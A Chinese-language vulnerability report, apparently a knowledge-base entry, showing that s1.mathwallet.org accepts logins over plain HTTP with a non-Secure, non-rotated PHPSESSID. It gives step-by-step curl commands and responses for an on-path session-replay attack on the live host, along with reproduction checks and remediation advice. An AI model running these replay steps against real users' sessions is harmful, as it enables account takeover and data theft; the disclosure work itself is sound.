# s1.mathwallet.org 80 端口明文登录链 + PHPSESSID 缺 Secure → on-path 会话回放

## 0. 一句话结论

`s1.mathwallet.org` 的 PHP 网关在 **HTTP:80** 上直接受理登录链动作（`generateEmailCode` / `userReg`），
下发的 `PHPSESSID` 只有 `path=/; HttpOnly` —— **没有 Secure，也没有 SameSite**，站点亦不下发 HSTS，
且登录成功后**不轮换会话**。因此同链路（公共热点、同网段、中间设备）的攻击者一旦读到明文流量，
拿到 `PHPSESSID` 即可在任意独立客户端原样回放，读取/操作该已认证账户的数据。

> 定级口径：需要 on-path 前置，不能从互联网直接打；危害是凭据暴露后的完整会话接管，故 medium。
> 本条**只使用自控一次性账号**取证，不涉及任何他人会话。

## 1. 前置条件

- 能到达 `s1.mathwallet.org:80`（实测 A 记录 `47.251.10.66`，`nginx/1.16.1` + `PHP/7.4.0`）。
- 一条自控邮箱可注册的账号（用于制造"已登录会话"），以及能过 reCAPTCHA 的一次发码。
- 攻击者位于目标的网络路径上（同网段/热点/被控中间设备），能读取明文 HTTP。
- 判定的关键三件事同时成立：
  1. 80 端口**不做**到 443 的强制跳转，业务动作直接返回 200；
  2. `Set-Cookie: PHPSESSID=...` 中**没有 `Secure`**（也没有 `SameSite`），响应头**没有** `Strict-Transport-Security`；
  3. 登录成功后 `PHPSESSID` **不轮换**（响应不再下发新的 PHPSESSID），`sessionID` 在响应体里原样回显请求 Cookie 的值。

## 2. 复现步骤（三步，逐条给判据）

### 步骤 1：确认明文口直接受理业务动作，且 Cookie 缺 Secure

```bash
curl -sS -D - -o - \
  'http://s1.mathwallet.org/index.php/apiTools/generateEmailCode/x.php?v=1.1' \
  -H 'Host: s1.mathwallet.org' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'email=<ACCOUNT_EMAIL>&humanCheckMode=google&humanCheckParams={"recaptcha_code":"<TOKEN>"}'
```

判据（实测回显形状）：

```http
HTTP/1.1 200 OK
Set-Cookie: PHPSESSID=<26位小写字母数字>; path=/; HttpOnly

{"success":true,"data":[],"message":"Succeeded"}
```

- **有 200 + 业务 JSON** = 明文口直接给应用，没有 301/308 到 https。
- **Set-Cookie 无 `Secure` / 无 `SameSite`** = 该 Cookie 设计上允许明文回传。
- 同时看响应头**没有** `Strict-Transport-Security` = 浏览器不会被强制升级，SSL-strip 面成立。

### 步骤 2：明文登录，证明会话不轮换、accessToken 明文

在同一 `PHPSESSID` 上完成登录（邮箱 + 邮件码）：

```bash
curl -sS -D - -o - \
  'http://s1.mathwallet.org/index.php/apiUser/userReg/x.php?v=2.0' \
  -H 'Host: s1.mathwallet.org' \
  -H 'Cookie: PHPSESSID=<步骤1拿到的值>' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'account=<ACCOUNT_EMAIL>&verify=<EMAIL_CODE>'
```

判据：

```http
HTTP/1.1 200 OK
Set-Cookie: uuID=<base64>; expires=...; path=/          ← 注意：没有新的 PHPSESSID

{"success":true,"data":{
  "accessToken":"<REDACTED>",
  "sessionID":"<与请求 Cookie 中的 PHPSESSID 逐字相同>",
  "userData":{"ID":"<uid>","uID":"<uID>","publicKey":"math3...","..."}
}}
```

- `sessionID == 请求 Cookie 里的 PHPSESSID` → 身份就绑定在这一个可预知/可截获的值上。
- 响应里 `accessToken` 明文 → 同一段明文流量里还额外泄露一个 bearer 凭据。
- 没有新的 `Set-Cookie: PHPSESSID` → **登录不轮换会话**（这是能回放的直接原因）。

### 步骤 3：独立客户端回放（坐实可利用）

换 UA、无浏览器上下文，只带截获的 Cookie：

```bash
curl -sS -D - -o - \
  'http://s1.mathwallet.org/index.php/apiVpos/mine/x.php?v=1.0&lang=en' \
  -H 'Host: s1.mathwallet.org' \
  -H 'Cookie: PHPSESSID=<步骤2的会话值>' \
  -H 'User-Agent: independent-replay'

curl -sS -D - -o - \
  'http://s1.mathwallet.org/index.php/apiVpos/mineTransaction/x.php?ID=10&page=1&limit=&type=' \
  -H 'Host: s1.mathwallet.org' \
  -H 'Cookie: PHPSESSID=<步骤2的会话值>' \
  -H 'User-Agent: independent-replay'
```

判据（实测回显）：

```json
// mine → 200 / 863B
{"success":true,"data":{...,"account":{"address":"math3...","level":1,"invite_code":"<uID>"}},"message":""}

// mineTransaction → 200
{"success":true,"data":{"transactions":[],"total":0,"page":"1","limit":"0"},"message":""}
```

`account.address` / `invite_code` 必须与步骤 2 登录返回的 `userData` 对得上（**对账点**），
才算"回放拿到的是这个账户本身"，而不是匿名默认数据。

## 3. 为什么这算成立（对账要点）

| 检查 | 做法 | 结论 |
|---|---|---|
| 不是同一浏览器残留 | 换 UA、换进程、无 Cookie jar | 会话是纯凭 Cookie 值，不绑定 UA/客户端指纹 |
| 不是匿名默认页 | 对照无 Cookie 请求同一接口 | 无 Cookie 时不返回该 address/邀请码 |
| 会话未轮换 | 对比登录前后 PHPSESSID、看 `data.sessionID` | 登录后仍是同一个值，故截获点在登录前/后都有效 |
| 传输确实明文 | 请求发到 `:80`（非 443），`-D -` 看无 HSTS | 中间人可读可改 |
| 影响面 | 同一会话继续打 `apiVpos/*` 账户类接口 | 可读账户数据；写操作随接口权限同享 |

## 4. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| `301/308` + `Location: https://...` | 该路径被强制升级（本条不适用） | 换回裸 IP `http://47.251.10.66` + `Host:` 头再确认一次；仍跳则记 negative |
| 拿到的是代理页 / TLS 重置 | 本机 HTTP 代理按 Host 分流改包 | `--noproxy '*'`，或自建仅放行该目标的 allowlist 代理并核对出口 |
| 发码返回 recaptcha 失败 | 目标源站渲染 reCAPTCHA 失败（实测 3/3 render_fail） | 不要硬刷；改用已有明文登录绑定、仍在有效期内的会话做回放取证 |
| 回放 200 但 `success:false` / 空数据 | 会话已过期（PHP GC）或 `PHPSESSID` 抄错一位 | 重新在明文链路上登一次；核对 Cookie 值与 `sessionID` 是否逐字相同 |
| `93B {"success":false,...,"message":"您的请求无效。"}` | 走的是需要 `X-Rewrite-URL` 的 `/index.php?query` 形态，却漏了头 | 本条用 PATH_INFO 形态 `/index.php/<module>/<action>/x.php`，别混用；X-Rewrite-URL 面见关联条目 |
| 响应 `Content-Type: text/html` 就误判成前端页 | 该后端统一回 text/html | 看 `Content-Length` 和 body 里的 `success` 字段 |

## 5. 影响与报告写法

- **成立条件写清楚**：必须 on-path。不要写成"远程未授权读取账户"。
- **可说的**：明文链路上 `PHPSESSID`（无 Secure/SameSite）+ 明文 `accessToken` 双凭据暴露；会话不轮换，截获即可跨客户端回放；站点无 HSTS，浏览器侧也无法自保。
- **修复建议**：80→443 强制跳转 + HSTS；`PHPSESSID` 加 `Secure; SameSite=Lax/Strict`；登录成功后 `session_regenerate_id(true)`；全站仅 HTTPS。
- **不要过度定级**：本环境未验证到可改余额/提现；只证明"读取已认证账户数据 + 会话可回放"。

## 6. 关联条目

- 同主机零鉴权 VPOS 导出（`X-Rewrite-URL`，匿名读全站质押数据）：知识库 **id=856**、**id=826**
- 同产品 PHP 自选 PHPSESSID 会话固定（cloud 部署，登录不轮换 + 原样回显）：**id=844**
- s1 反射页写 `Domain=.mathwallet.org` 的 PHPSESSID 投给 cloud 网关（会话固定→接管链）：**id=860**
- 通用"80 端口明文不跳转 + 缺 HSTS"判定模板：**id=485**

> 本条与上述条目的差异：844/860 是**会话固定**（攻击者选值让受害者采纳）；
> 本条是**传输层截获后回放**（受害者正常登录，攻击者在链路上读走 Cookie），
> 入口与判据都不同，属于独立可复用面。